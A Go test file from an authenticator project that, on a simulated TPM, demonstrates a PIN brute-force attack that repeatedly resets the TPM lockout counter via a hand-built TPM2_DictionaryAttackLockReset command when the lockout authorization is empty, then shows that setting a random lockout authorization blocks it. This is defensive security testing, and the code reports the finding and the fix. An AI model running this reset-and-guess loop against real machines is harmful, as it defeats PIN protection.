package tpm

import (
	"bytes"
	"crypto/rand"
	"encoding/binary"
	"errors"
	"fmt"
	"testing"

	"github.com/google/go-tpm/tpm2"

	"davidanastasov.com/signet/authenticator/internal/tpmtest"
)

// Attack 3b: malware with access to the TPM, but not the PIN, guesses until the
// TPM locks out, resets the lockout counter, and guesses on.
//
// TPM2_DictionaryAttackLockReset needs the lockout authorization, which is
// empty unless someone set it, as on most Linux machines. With it empty, the
// lockout limits nothing for a process that can open the TPM: guessing is
// unlimited, only as fast as the chip. This test shows that, and that a set
// lockout authorization stops it.
//
// FINDING TO DISCUSS: it affects every TPM+PIN scheme that relies on the
// lockout, PR #44 included. Fixes: set a random lockout authorization (one
// write to persistent TPM state: the owner's decision), and the separate system
// user, so user programs cannot open the TPM. Check a real machine with
// `tpm2_getcap properties-variable | grep -i lockoutAuthSet`.
func TestAttackLockoutReset(t *testing.T) {
	sw := tpmtest.Start(t)
	dev, err := New(sw.Path)
	if err != nil {
		t.Fatal(err)
	}
	right := bytes.Repeat([]byte("a"), AuthSize)
	wrong := bytes.Repeat([]byte("b"), AuthSize)
	pin, err := dev.NewLock(right)
	if err != nil {
		t.Fatal(err)
	}
	limit, err := dev.Lockout()
	if err != nil {
		t.Fatal(err)
	}

	// guessUntilLocked returns how many wrong guesses the TPM took.
	guessUntilLocked := func() int {
		t.Helper()
		n := 0
		for {
			err := dev.CheckPIN(pin, wrong)
			if errors.Is(err, ErrLockout) {
				return n
			}
			if !errors.Is(err, ErrWrongPIN) {
				t.Fatalf("guess: %v", err)
			}
			n++
		}
	}

	// 1. Default: empty lockout authorization.
	const rounds = 3
	guesses := 0
	for range rounds {
		guesses += guessUntilLocked()
		if rc := lockReset(t, sw.Path, nil); rc != nil {
			t.Fatalf("reset with empty lockout authorization: %v", rc)
		}
	}
	if err := dev.CheckPIN(pin, right); err != nil {
		t.Fatalf("right PIN after resets: %v", err)
	}
	if guesses <= int(limit.Max) {
		t.Fatalf("only %d guesses for a limit of %d", guesses, limit.Max)
	}
	t.Logf("FINDING: %d wrong guesses for a limit of %d; the lockout was reset %d times", guesses, limit.Max, rounds)
	fmt.Printf("EVAL\t3b-lockout-reset (empty lockout auth)\tUNLIMITED guessing\t%d guesses for a limit of %d, counter reset %d times without any secret\n",
		guesses, limit.Max, rounds)

	// 2. Mitigation: a random lockout authorization.
	lockoutAuth := make([]byte, 32)
	if _, err := rand.Read(lockoutAuth); err != nil {
		t.Fatal(err)
	}
	conn, err := openPath(sw.Path)
	if err != nil {
		t.Fatal(err)
	}
	_, err = tpm2.HierarchyChangeAuth{
		AuthHandle: tpm2.AuthHandle{Handle: tpm2.TPMRHLockout, Auth: tpm2.PasswordAuth(nil)},
		NewAuth:    tpm2.TPM2BAuth{Buffer: lockoutAuth},
	}.Execute(conn)
	_ = conn.Close()
	if err != nil {
		t.Fatalf("set lockout authorization: %v", err)
	}
	guessUntilLocked()
	rc := lockReset(t, sw.Path, nil)
	if rc == nil {
		t.Fatal("reset succeeded without the lockout authorization")
	}
	if err := dev.CheckPIN(pin, wrong); !errors.Is(err, ErrLockout) {
		t.Fatalf("after a refused reset: want ErrLockout, got %v", err)
	}
	fmt.Printf("EVAL\t3b-lockout-reset (lockout auth set)\tblocked\treset refused: %v\n", rc)
}

// lockReset sends TPM2_DictionaryAttackLockReset for TPM_RH_LOCKOUT with a
// password session. go-tpm's tpm2 package has no type for this command, so it
// is written out: header, handle, authorization area. It returns the TPM's
// response code as an error, or nil on success.
func lockReset(t *testing.T, path string, auth []byte) error {
	t.Helper()
	conn, err := openPath(path)
	if err != nil {
		t.Fatal(err)
	}
	defer func() { _ = conn.Close() }()

	session := binary.BigEndian.AppendUint32(nil, uint32(tpm2.TPMRSPW))
	session = append(session, 0, 0) // no nonce
	session = append(session, 0)    // session attributes
	session = binary.BigEndian.AppendUint16(session, uint16(len(auth)))
	session = append(session, auth...)

	cmd := binary.BigEndian.AppendUint16(nil, uint16(tpm2.TPMSTSessions))
	cmd = append(cmd, 0, 0, 0, 0) // size, filled in below
	cmd = binary.BigEndian.AppendUint32(cmd, uint32(tpm2.TPMCCDictionaryAttackLockReset))
	cmd = binary.BigEndian.AppendUint32(cmd, uint32(tpm2.TPMRHLockout))
	cmd = binary.BigEndian.AppendUint32(cmd, uint32(len(session)))
	cmd = append(cmd, session...)
	binary.BigEndian.PutUint32(cmd[2:], uint32(len(cmd))) //nolint:gosec // a few dozen bytes

	rsp, err := conn.Send(cmd)
	if err != nil {
		t.Fatal(err)
	}
	if len(rsp) < 10 {
		t.Fatalf("short response %x", rsp)
	}
	if rc := tpm2.TPMRC(binary.BigEndian.Uint32(rsp[6:10])); rc != tpm2.TPMRCSuccess {
		return rc
	}
	return nil
}
